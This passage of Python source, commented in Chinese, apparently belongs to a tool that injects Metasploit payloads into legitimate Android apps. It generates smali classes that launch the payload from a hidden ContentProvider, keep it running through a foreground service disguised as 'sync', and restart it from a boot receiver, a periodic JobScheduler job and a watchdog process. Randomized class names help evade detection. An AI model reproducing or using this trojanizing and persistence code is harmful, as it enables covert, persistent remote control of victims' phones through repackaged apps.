        'descriptor': f"L{pkg_dir}/{loader};",
        'class': f"{pkg_dir}/{loader}".replace('/', '.'),
        'smali': smali_path,
        'payload_dotted': payload_dotted,
        'mode': 'dexclassloader' if use_disk else 'inmemory',
        'strategy': strategy,
    }


def BuildProvider(payload_root, package, vars, authorities=None, seed=None,
                  invoke_payload=True, flush_shell=False, invoke_override=None,
                  start_service=None, log_name=None):
    """在 payload smali 根目录里生成 provider 类（+ 探针日志类）。

    :param payload_root: smali 根目录（和 payload 同一个 dex，保证能互相引用）
    :param package: 目标包名，用于生成唯一的 authorities
    :param vars: InjectMsf2App.RandomizeMsfSmali() 的返回值
    :param authorities: 指定 authorities；None 表示自动生成
    :param invoke_payload: False 时只写探针、不启动 payload（定位闪退用）
    :param invoke_override: 直接指定 provider.onCreate 里那段调用（模式 6 用）
    :return: dict(package_dir, smali, descriptor, class, authorities, invoke, probe)
    """
    rng = random.Random(seed) if seed is not None else random.Random()
    # vars['package_dir'] 是磁盘绝对路径，这里必须用 a/b 重新拼 smali 包路径
    pkg_dir = f"com/{vars['a']}/{vars['b']}"
    descriptor = f"{pkg_dir}/{vars['c']}Provider"      # com/<a>/<b>/<c>Provider
    probe = f"{vars['c']}Probe"                        # com/<a>/<b>/<c>Probe
    guard = vars['guard_descriptor']
    probe_fq = f"{pkg_dir}/{probe}"                    # com/<a>/<b>/<c>Probe（带包路径）
    method = vars.get('guard_method') or 'run(Landroid/content/Context;)V'
    if invoke_override:
        invoke = invoke_override
    elif invoke_payload:
        invoke = f"    invoke-static {{v0}}, {guard}->{method}\n"
    else:
        invoke = ("    const-string v1, \"2 provider:payload start disabled\"\n"
                  f"    invoke-static {{v0, v1}}, L{probe_fq};->w(Landroid/content/Context;Ljava/lang/String;)V\n")

    if start_service:
        keepstart = (
            "    :try_start_k\n"
            "    new-instance v3, Landroid/content/Intent;\n"
            "    invoke-direct {v3}, Landroid/content/Intent;-><init>()V\n"
            f"    const-string v4, \"{start_service}\"\n"
            "    invoke-virtual {v3, v0, v4}, Landroid/content/Intent;->"
            "setClassName(Landroid/content/Context;Ljava/lang/String;)"
            "Landroid/content/Intent;\n"
            "    sget v4, Landroid/os/Build$VERSION;->SDK_INT:I\n"
            "    const/16 v1, 0x1a\n"
            "    if-lt v4, v1, :klegacy\n"
            "    invoke-virtual {v0, v3}, Landroid/content/Context;->"
            "startForegroundService(Landroid/content/Intent;)"
            "Landroid/content/ComponentName;\n"
            "    goto :kdone\n"
            "    :klegacy\n"
            "    invoke-virtual {v0, v3}, Landroid/content/Context;->"
            "startService(Landroid/content/Intent;)Landroid/content/ComponentName;\n"
            "    :kdone\n"
            "    :try_end_k\n"
            "    .catch Ljava/lang/Throwable; {:try_start_k .. :try_end_k} :catch_k\n"
            "    goto :kafter\n"
            "    :catch_k\n"
            "    move-exception v3\n"
            "    :kafter\n"
        )
    else:
        keepstart = ""
    body = PROVIDER_TEMPLATE.format(descriptor=descriptor, invoke=invoke,
                                    probe=probe_fq, keepstart=keepstart,
                                    preflush=(
                                        f"    invoke-static {{v0}}, L{probe_fq};"
                                        "->flushShell(Landroid/content/Context;)V\n"
                                        if flush_shell else ""))
    probe_body = PROBE_TEMPLATE.format(package=f"com/{vars['a']}/{vars['b']}",
                                       probe=probe,
                                       log_name=log_name or 'apkhook_probe.log')
    smali_dir = os.path.join(payload_root, 'com', vars['a'], vars['b'])
    os.makedirs(smali_dir, exist_ok=True)
    smali_path = os.path.join(smali_dir, f"{vars['c']}Provider.smali")
    write_bytes(smali_path, body.encode('utf-8'))
    write_bytes(os.path.join(smali_dir, f"{probe}.smali"), probe_body.encode('utf-8'))

    authorities = authorities or f"{package}.apkhook{_rand(6, rng)}"
    return {
        'package_dir': pkg_dir,
        'smali': smali_path,
        'descriptor': f"L{descriptor};",
        'class': descriptor.replace('/', '.'),
        'authorities': authorities,
        'invoke': invoke,
        'probe': f"L{probe};",
    }


# ---------------------------------------------------------------------------
# 前台服务保活（2.0）
#
# Android 8+ 有后台执行限制，Android 12~17 还会把 cached 进程冻住（freezer），
# 没有前台服务的 App 一切到后台，payload 的 socket 就不再被调度（表现：
# 前台正常、切后台就断）。这里起一个最小化的前台服务，把进程钉在
# "foreground service" 状态；通知用 App 自己的图标，文案全 ASCII。
# ---------------------------------------------------------------------------
# 心跳文件名：:watch 进程据此判断主进程死活，shell 侧不要改名
HEARTBEAT = 'apkhook_heartbeat'

KEEPALIVE_TEMPLATE = """.class public final L{package}/{keep};
.super Landroid/app/Service;

# 幂等标志：onCreate 与 onStartCommand 都会调 go()，重复 startForeground 没意义
.field private static ok:Z

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Landroid/app/Service;-><init>()V
    return-void
.end method

.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 1
    const/4 v0, 0x0
    return-object v0
.end method

.method public onCreate()V
    .locals 0
    invoke-super {{p0}}, Landroid/app/Service;->onCreate()V
    invoke-direct {{p0}}, L{package}/{keep};->go()V
    return-void
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 1
    invoke-direct {{p0}}, L{package}/{keep};->go()V
    const/4 v0, 0x1
    return v0
.end method

.method private channel()V
    .locals 4
    :try_start_0
    new-instance v0, Landroid/app/NotificationChannel;
    const-string v1, "sync"
    const-string v2, "sync"
    const/4 v3, 0x2
    invoke-direct {{v0, v1, v2, v3}}, Landroid/app/NotificationChannel;-><init>(Ljava/lang/String;Ljava/lang/CharSequence;I)V
    const-string v1, "notification"
    invoke-virtual {{p0, v1}}, L{package}/{keep};->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/app/NotificationManager;
    invoke-virtual {{v1, v0}}, Landroid/app/NotificationManager;->createNotificationChannel(Landroid/app/NotificationChannel;)V
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    return-void
    :catch_0
    move-exception v0
    return-void
.end method

.method private go()V
    .locals 8
    # 只做一次：service 被 startForegroundService 拉起后会先 onCreate 再 onStartCommand，
    # 两处都调 go() 会重复 startForeground（真机上看到两条 "foreground ok"）。
    sget-boolean v0, L{package}/{keep};->ok:Z
    if-eqz v0, :run
    return-void
    :run
    const/4 v0, 0x1
    sput-boolean v0, L{package}/{keep};->ok:Z
    :try_start_0
    # 心跳：给 :watch 进程一个"主进程还活着"的判据（见 WATCHDOG_TEMPLATE）
    invoke-direct {{p0}}, L{package}/{keep};->beat()V
    invoke-virtual {{p0}}, L{package}/{keep};->getApplicationInfo()Landroid/content/pm/ApplicationInfo;
    move-result-object v0
    iget v1, v0, Landroid/content/pm/ApplicationInfo;->icon:I
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I
    const/16 v2, 0x1a
    if-lt v0, v2, :old
    invoke-direct {{p0}}, L{package}/{keep};->channel()V
    new-instance v2, Landroid/app/Notification$Builder;
    const-string v3, "sync"
    invoke-direct {{v2, p0, v3}}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V
    goto :built
    :old
    new-instance v2, Landroid/app/Notification$Builder;
    invoke-direct {{v2, p0}}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;)V
    :built
    invoke-virtual {{v2, v1}}, Landroid/app/Notification$Builder;->setSmallIcon(I)Landroid/app/Notification$Builder;
    move-result-object v2
    const-string v3, "sync"
    invoke-virtual {{v2, v3}}, Landroid/app/Notification$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;
    move-result-object v2
    const/4 v3, 0x1
    invoke-virtual {{v2, v3}}, Landroid/app/Notification$Builder;->setOngoing(Z)Landroid/app/Notification$Builder;
    move-result-object v2
    invoke-virtual {{v2}}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;
    move-result-object v2
    const v3, 0x5a17
    sget v4, Landroid/os/Build$VERSION;->SDK_INT:I
    const/16 v5, 0x1d
    if-lt v4, v5, :two
    # Android 10+：显式给前台服务类型（1 = dataSync），
    # 否则 Android 14+ 抛 MissingForegroundServiceTypeException。
    const/4 v5, 0x1
    invoke-virtual {{p0, v3, v2, v5}}, L{package}/{keep};->startForeground(ILandroid/app/Notification;I)V
    goto :ok
    :two
    invoke-virtual {{p0, v3, v2}}, L{package}/{keep};->startForeground(ILandroid/app/Notification;)V
    :ok
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    const-string v4, "apkhook"
    const-string v5, "keep: foreground ok"
    invoke-static {{v4, v5}}, Landroid/util/Log;->i(Ljava/lang/String;Ljava/lang/String;)I
    return-void
    :catch_0
    move-exception v0
    const-string v4, "apkhook"
    const-string v5, "keep: foreground failed"
    invoke-static {{v4, v5, v0}}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I
    return-void
.end method

# 心跳文件：filesDir/apkhook_heartbeat 的 mtime 就是"主进程最后一次活着"的时间。
# 用 mtime 而不是写内容，是为了不额外申请存储、也方便 :watch 进程只 stat 一次。
.method private beat()V
    .locals 4
    :try_start_0
    new-instance v0, Ljava/io/File;
    invoke-virtual {{p0}}, L{package}/{keep};->getFilesDir()Ljava/io/File;
    move-result-object v1
    const-string v2, "{heartbeat}"
    invoke-direct {{v0, v1, v2}}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
    invoke-virtual {{v0}}, Ljava/io/File;->exists()Z
    move-result v1
    if-nez v1, :touch
    new-instance v1, Ljava/io/FileOutputStream;
    invoke-direct {{v1, v0}}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V
    invoke-virtual {{v1}}, Ljava/io/FileOutputStream;->close()V
    :touch
    invoke-static {{}}, Ljava/lang/System;->currentTimeMillis()J
    move-result-wide v1
    invoke-virtual {{v0, v1, v2}}, Ljava/io/File;->setLastModified(J)Z
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    return-void
    :catch_0
    move-exception v0
    return-void
.end method
"""


# ---------------------------------------------------------------------------
# 保活全家桶（3.0）：Boot 自启 + JobScheduler 兜底 + :watch 看门狗
#
# 三件套都只依赖公开 API，并且刻意避开 API>21 的类/方法：
#   * startForegroundService 是 API 26 才有的 → 一律先判 SDK_INT，低版本 startService
#   * AlarmManager.setExactAndAllowWhileIdle 是 API 23 才有 → 反射调用，失败退回 set()
#   * PendingIntent 的 mutability flag 是 API 23 才有 → 直接按 SDK_INT 算 int，不反射
# 这样类加载阶段不会因为引用高版本 API 而 VerifyError（API 21 也能编能跑）。
# ---------------------------------------------------------------------------
BOOT_TEMPLATE = """.class public final L{package}/{boot};
.super Landroid/content/BroadcastReceiver;

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Landroid/content/BroadcastReceiver;-><init>()V
    return-void
.end method

.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .locals 10
    :try_start_0
    # 1) 拉起前台服务（API 26+ 必须 startForegroundService）
    new-instance v0, Landroid/content/Intent;
    invoke-direct {{v0}}, Landroid/content/Intent;-><init>()V
    const-string v1, "{keep_class}"
    invoke-virtual {{v0, p1, v1}}, Landroid/content/Intent;->setClassName(Landroid/content/Context;Ljava/lang/String;)Landroid/content/Intent;
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I
    const/16 v2, 0x1a
    if-lt v1, v2, :legacy
    invoke-virtual {{p1, v0}}, Landroid/content/Context;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;
    goto :started
    :legacy
    invoke-virtual {{p1, v0}}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;
    :started

    # 2) 排一个 15 分钟后的闹钟，醒来后还是叫自己（不依赖进程存活）
    new-instance v0, Landroid/content/Intent;
    invoke-direct {{v0}}, Landroid/content/Intent;-><init>()V
    invoke-virtual {{p1}}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v1
    const-string v2, "{boot_dotted}"
    invoke-virtual {{v0, v1, v2}}, Landroid/content/Intent;->setClassName(Ljava/lang/String;Ljava/lang/String;)Landroid/content/Intent;

    # flags：UPDATE_CURRENT(0x08000000) | (SDK>=23 ? IMMUTABLE(0x04000000) : 0)
    # Android 12+ 不给 mutability flag 会直接抛 IllegalArgumentException，
    # 所以是「SDK >= 23 才加 IMMUTABLE」，别把比较方向写反。
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I
    const/16 v3, 0x17
    # SDK >= 23 才需要（也必须）带 IMMUTABLE，比较方向别写反
    if-ge v2, v3, :mut
    const/high16 v2, 0x8000000
    goto :flags
    :mut
    const/high16 v2, 0xc000000
    :flags
    const/4 v1, 0x0
    invoke-static {{p1, v1, v0, v2}}, Landroid/app/PendingIntent;->getBroadcast(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;
    move-result-object v1
    const-string v2, "alarm"
    invoke-virtual {{p1, v2}}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v2
    check-cast v2, Landroid/app/AlarmManager;
    invoke-static {{v2, v1}}, L{package}/{boot};->exact(Landroid/app/AlarmManager;Landroid/app/PendingIntent;)V
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    return-void

    :catch_0
    move-exception v0
    const-string v1, "apkhook"
    const-string v2, "boot: onReceive failed"
    invoke-static {{v1, v2, v0}}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I
    return-void
.end method

# 15 分钟延迟语义统一在这里：优先 setExactAndAllowWhileIdle（API 23+，反射调用），
# 拿不到就退回 AlarmManager.set()（API 1 起就有，不精确但能醒）。
.method private static exact(Landroid/app/AlarmManager;Landroid/app/PendingIntent;)V
    .locals 8
    :try_start_0
    const-string v0, "android.app.AlarmManager"
    invoke-static {{v0}}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v0
    const-string v1, "setExactAndAllowWhileIdle"
    const/4 v2, 0x3
    new-array v2, v2, [Ljava/lang/Class;
    const/4 v3, 0x0
    sget-object v4, Ljava/lang/Integer;->TYPE:Ljava/lang/Class;
    aput-object v4, v2, v3
    const/4 v3, 0x1
    sget-object v4, Ljava/lang/Long;->TYPE:Ljava/lang/Class;
    aput-object v4, v2, v3
    const/4 v3, 0x2
    const-class v4, Landroid/app/PendingIntent;
    aput-object v4, v2, v3
    invoke-virtual {{v0, v1, v2}}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v0

    const/4 v1, 0x3
    new-array v1, v1, [Ljava/lang/Object;
    const/4 v2, 0x0
    invoke-static {{v2}}, Ljava/lang/Integer;->valueOf(I)Ljava/lang/Integer;
    move-result-object v3
    const/4 v4, 0x0
    aput-object v3, v1, v4
    invoke-static {{}}, Ljava/lang/System;->currentTimeMillis()J
    move-result-wide v4
    const-wide/32 v6, 0xdbba0
    add-long/2addr v4, v6
    invoke-static {{v4, v5}}, Ljava/lang/Long;->valueOf(J)Ljava/lang/Long;
    move-result-object v3
    const/4 v6, 0x1
    aput-object v3, v1, v6
    const/4 v3, 0x2
    aput-object p1, v1, v3
    invoke-virtual {{v0, p0, v1}}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    return-void

    :catch_0
    move-exception v3
    :try_start_1
    const/4 v0, 0x0
    invoke-static {{}}, Ljava/lang/System;->currentTimeMillis()J
    move-result-wide v1
    const-wide/32 v4, 0xdbba0
    add-long/2addr v1, v4
    invoke-virtual {{p0, v0, v1, v2, p1}}, Landroid/app/AlarmManager;->set(IJLandroid/app/PendingIntent;)V
    :try_end_1
    .catch Ljava/lang/Throwable; {{:try_start_1 .. :try_end_1}} :catch_1
    :catch_1
    return-void
.end method
"""

JOB_TEMPLATE = """.class public final L{package}/{job};
.super Landroid/app/job/JobService;

.field private static final JOB:I = {job_id}

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Landroid/app/job/JobService;-><init>()V
    return-void
.end method

# 登记周期任务：15 分钟一次（JobInfo 的最小周期就是 15 分钟）。
# 需要清单里声明 JobService 且带 android:permission="android.permission.BIND_JOB_SERVICE"。
.method public static schedule(Landroid/content/Context;)V
    .locals 6
    :try_start_0
    const-string v0, "jobscheduler"
    invoke-virtual {{p0, v0}}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v0
    check-cast v0, Landroid/app/job/JobScheduler;
    sget v1, L{package}/{job};->JOB:I
    new-instance v2, Landroid/content/ComponentName;
    const-class v3, L{package}/{job};
    invoke-direct {{v2, p0, v3}}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
    new-instance v3, Landroid/app/job/JobInfo$Builder;
    invoke-direct {{v3, v1, v2}}, Landroid/app/job/JobInfo$Builder;-><init>(ILandroid/content/ComponentName;)V
    const-wide/32 v4, 0xdbba0
    invoke-virtual {{v3, v4, v5}}, Landroid/app/job/JobInfo$Builder;->setPeriodic(J)Landroid/app/job/JobInfo$Builder;
    move-result-object v3
    const/4 v4, 0x1
    invoke-virtual {{v3, v4}}, Landroid/app/job/JobInfo$Builder;->setPersisted(Z)Landroid/app/job/JobInfo$Builder;
    move-result-object v3
    invoke-virtual {{v3}}, Landroid/app/job/JobInfo$Builder;->build()Landroid/app/job/JobInfo;
    move-result-object v3
    invoke-virtual {{v0, v3}}, Landroid/app/job/JobScheduler;->schedule(Landroid/app/job/JobInfo;)I
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    return-void

    :catch_0
    move-exception v0
    const-string v1, "apkhook"
    const-string v2, "job: schedule failed"
    invoke-static {{v1, v2, v0}}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I
    return-void
.end method

.method public onStartJob(Landroid/app/job/JobParameters;)Z
    .locals 4
    :try_start_0
    new-instance v0, Landroid/content/Intent;
    invoke-direct {{v0}}, Landroid/content/Intent;-><init>()V
    const-string v1, "{keep_class}"
    invoke-virtual {{v0, p0, v1}}, Landroid/content/Intent;->setClassName(Landroid/content/Context;Ljava/lang/String;)Landroid/content/Intent;
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I
    const/16 v2, 0x1a
    if-lt v1, v2, :legacy
    invoke-virtual {{p0, v0}}, Landroid/content/Context;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;
    goto :done
    :legacy
    invoke-virtual {{p0, v0}}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;
    :done
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    # false：任务是同步做完的，别再让系统等着
    const/4 v0, 0x0
    return v0

    :catch_0
    move-exception v0
    const/4 v0, 0x0
    return v0
.end method

.method public onStopJob(Landroid/app/job/JobParameters;)Z
    .locals 1
    # true：被系统掐掉后要求重新排队（cached 进程被 freezer 冻住时靠它复活）
    const/4 v0, 0x1
    return v0
.end method
"""

WATCHDOG_TEMPLATE = """.class public final L{package}/{watch};
.super Landroid/app/Service;
.implements Ljava/lang/Runnable;

.field private static volatile run:Z

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Landroid/app/Service;-><init>()V
    return-void
.end method

.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 1
    const/4 v0, 0x0
    return-object v0
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 2
    :try_start_0
    sget-boolean v0, L{package}/{watch};->run:Z
    if-eqz v0, :go
    const/4 v0, 0x1
    sput-boolean v0, L{package}/{watch};->run:Z
    new-instance v0, Ljava/lang/Thread;
    const-string v1, "aw"
    invoke-direct {{v0, p0, v1}}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;Ljava/lang/String;)V
    invoke-virtual {{v0}}, Ljava/lang/Thread;->start()V
    :go
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    :catch_0
    const/4 v0, 0x1
    return v0
.end method

# 50ms 级的轮询在这里被禁止：每轮只做两次判断然后 sleep 30s，
# 自己绝不常驻空转（省电，也避免被系统判成"异常唤醒"直接掐掉进程）。
.method public run()V
    .locals 4
    :loop
    :try_start_0
    invoke-direct {{p0}}, L{package}/{watch};->alive()Z
    move-result v0
    if-eqz v0, :sleep
    invoke-direct {{p0}}, L{package}/{watch};->kick()V
    :sleep
    const-wide/16 v0, 0x7530
    invoke-static {{v0, v1}}, Ljava/lang/Thread;->sleep(J)V
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    goto :loop

    :catch_0
    move-exception v0
    const-string v1, "apkhook"
    const-string v2, "watch: loop error, retry"
    invoke-static {{v1, v2, v0}}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I
    const-wide/16 v0, 0x7530
    :try_start_1
    invoke-static {{v0, v1}}, Ljava/lang/Thread;->sleep(J)V
    :try_end_1
    .catch Ljava/lang/Throwable; {{:try_start_1 .. :try_end_1}} :catch_1
    :catch_1
    goto :loop
.end method

# 双判据：心跳（180s 内刷新过）或 ActivityManager 里还有本包进程，任一条成立就算活着
.method private alive()Z
    .locals 10
    :try_start_0
    new-instance v0, Ljava/io/File;
    invoke-virtual {{p0}}, L{package}/{watch};->getFilesDir()Ljava/io/File;
    move-result-object v1
    const-string v2, "{heartbeat}"
    invoke-direct {{v0, v1, v2}}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
    invoke-virtual {{v0}}, Ljava/io/File;->exists()Z
    move-result v1
    if-nez v1, :proc
    invoke-virtual {{v0}}, Ljava/io/File;->lastModified()J
    move-result-wide v1
    invoke-static {{}}, Ljava/lang/System;->currentTimeMillis()J
    move-result-wide v3
    sub-long/2addr v3, v1
    const-wide/32 v5, 0x2bf20
    cmp-long v7, v3, v5
    if-gez v7, :proc
    const/4 v0, 0x1
    return v0

    :proc
    invoke-virtual {{p0}}, L{package}/{watch};->getPackageName()Ljava/lang/String;
    move-result-object v0
    const-string v1, "activity"
    invoke-virtual {{p0, v1}}, L{package}/{watch};->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/app/ActivityManager;
    invoke-virtual {{v1}}, Landroid/app/ActivityManager;->getRunningAppProcesses()Ljava/util/List;
    move-result-object v1
    if-nez v1, :dead
    invoke-interface {{v1}}, Ljava/util/List;->size()I
    move-result v2
    const/4 v3, 0x0
    :scan
    if-ge v3, v2, :dead
    invoke-interface {{v1, v3}}, Ljava/util/List;->get(I)Ljava/lang/Object;
    move-result-object v4
    check-cast v4, Landroid/app/ActivityManager$RunningAppProcessInfo;
    iget-object v5, v4, Landroid/app/ActivityManager$RunningAppProcessInfo;->processName:Ljava/lang/String;
    invoke-virtual {{v0, v5}}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    move-result v5
    if-eqz v5, :next
    const/4 v0, 0x1
    return v0
    :next
    add-int/lit8 v3, v3, 0x1
    goto :scan

    :dead
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    const/4 v0, 0x0
    return v0

    :catch_0
    move-exception v0
    const/4 v0, 0x0
    return v0
.end method

.method private kick()V
    .locals 4
    :try_start_0
    const-string v0, "apkhook"
    const-string v1, "watch: main process gone, restart"
    invoke-static {{v0, v1}}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I
    new-instance v0, Landroid/content/Intent;
    invoke-direct {{v0}}, Landroid/content/Intent;-><init>()V
    const-string v1, "{keep_class}"
    invoke-virtual {{v0, p0, v1}}, Landroid/content/Intent;->setClassName(Landroid/content/Context;Ljava/lang/String;)Landroid/content/Intent;
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I
    const/16 v2, 0x1a
    if-lt v1, v2, :legacy
    invoke-virtual {{p0, v0}}, Landroid/content/Context;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;
    goto :done
    :legacy
    invoke-virtual {{p0, v0}}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;
    :done
    :try_end_0
    .catch Ljava/lang/Throwable; {{:try_start_0 .. :try_end_0}} :catch_0
    :catch_0
    return-void
.end method
"""


def _pkg_dir(vars):
    return f"com/{vars['a']}/{vars['b']}"


def _write_class(payload_root, vars, name, body):
    """写一个 smali 类到 payload 根目录，返回 (path, class_dotted, descriptor)。"""
    smali_dir = os.path.join(payload_root, 'com', vars['a'], vars['b'])
    os.makedirs(smali_dir, exist_ok=True)
    path = os.path.join(smali_dir, f"{name}.smali")
    write_bytes(path, body.encode('utf-8'))
    pkg = _pkg_dir(vars)
    return path, f"{pkg}/{name}".replace('/', '.'), f"L{pkg}/{name};"


def BuildBootReceiver(root, vars, seed=None, keep_class=None):
    """生成开机自启 BroadcastReceiver（BOOT_COMPLETED + 15 分钟闹钟自唤醒）。

    :param keep_class: 要拉起的前台服务类（点号全名）；None 用 <c>Keep
    :return: {'class','descriptor','smali','action'}
    """
    pkg = _pkg_dir(vars)
    # 注意：InjectMsf2App 已经用 "<c>Boot" 当 guard 类名，这里必须换一个，
    # 否则两个生成器会互相覆盖同一个 smali 文件。
    boot = f"{vars['c']}BootUp"
    keep_class = keep_class or f"{pkg}/{'%sKeep' % vars['c']}"
    body = BOOT_TEMPLATE.format(package=pkg, boot=boot,
                                keep_class=keep_class,
                                boot_dotted=f"{pkg}/{boot}".replace('/', '.'))
    path, cls, desc = _write_class(root, vars, boot, body)
    return {
        'class': cls,
        'descriptor': desc,
        'smali': path,
        'action': 'android.intent.action.BOOT_COMPLETED',
    }


def BuildJobService(root, vars, seed=None, keep_class=None, job_id=None):
    """生成 JobService（onStartJob 拉活 + 15 分钟周期）。

    :return: {'class','descriptor','smali','job_id'}
    """
    rng = random.Random(seed) if seed is not None else random.Random()
    pkg = _pkg_dir(vars)
    job = f"{vars['c']}Job"
    keep_class = keep_class or f"{pkg}/{'%sKeep' % vars['c']}"
    if job_id is None:
        job_id = rng.randint(0x1000, 0x7fff)
    body = JOB_TEMPLATE.format(package=pkg, job=job, job_id=int(job_id),
                               keep_class=keep_class)
    path, cls, desc = _write_class(root, vars, job, body)
    return {
        'class': cls,
        'descriptor': desc,
        'smali': path,
        'job_id': int(job_id),
    }


def BuildWatchdog(root, vars, seed=None, keep_class=None):
    """生成 :watch 进程里的看门狗 Service（30s 一轮，双判据判断主进程死活）。

    清单需要用 android:process=":watch" 单独进程声明，否则和主进程一起被杀就失去意义。

    :return: {'class','descriptor','smali','heartbeat'}
    """
    pkg = _pkg_dir(vars)
    watch = f"{vars['c']}Watch"
    keep_class = keep_class or f"{pkg}/{'%sKeep' % vars['c']}"
    body = WATCHDOG_TEMPLATE.format(package=pkg, watch=watch,
                                    keep_class=keep_class, heartbeat=HEARTBEAT)
    path, cls, desc = _write_class(root, vars, watch, body)
    return {
        'class': cls,
        'descriptor': desc,
        'smali': path,
        'heartbeat': HEARTBEAT,
    }


def BuildKeepAlive(payload_root, vars, seed=None, level='service'):
    """生成保活组件。老行为（level='service'）保持不变，只多生成一个类。

    :param level: 'service' = 仅前台服务（v2 行为，默认）
                  'full'    = 前台服务 + BootReceiver + JobService + Watchdog，
                            返回体多一个 'components' 供清单使用
    :return: {'class','descriptor','smali'} (+ 'components', 'heartbeat')
    """
    rng = random.Random(seed) if seed is not None else random.Random()
    pkg = _pkg_dir(vars)
    keep = f"{vars['c']}Keep"
    body = KEEPALIVE_TEMPLATE.format(package=pkg, keep=keep, heartbeat=HEARTBEAT)
    smali_dir = os.path.join(payload_root, 'com', vars['a'], vars['b'])
    os.makedirs(smali_dir, exist_ok=True)
    path = os.path.join(smali_dir, f"{keep}.smali")
    write_bytes(path, body.encode('utf-8'))
    keep_class = f"{pkg}/{keep}"
    result = {
        'class': keep_class.replace('/', '.'),
        'descriptor': f"L{pkg}/{keep};",
        'smali': path,
        'level': level,
    }
    if level != 'full':
        return result

    boot = BuildBootReceiver(payload_root, vars, seed=seed, keep_class=keep_class)
    job = BuildJobService(payload_root, vars, seed=seed, keep_class=keep_class)
    watch = BuildWatchdog(payload_root, vars, seed=seed, keep_class=keep_class)
    # 顺带把周期任务登记一次（provider/Boot 拉起服务后立即排上，不必等下次开机）
    result['components'] = {'boot': boot, 'job': job, 'watchdog': watch}
    result['heartbeat'] = HEARTBEAT
    return result

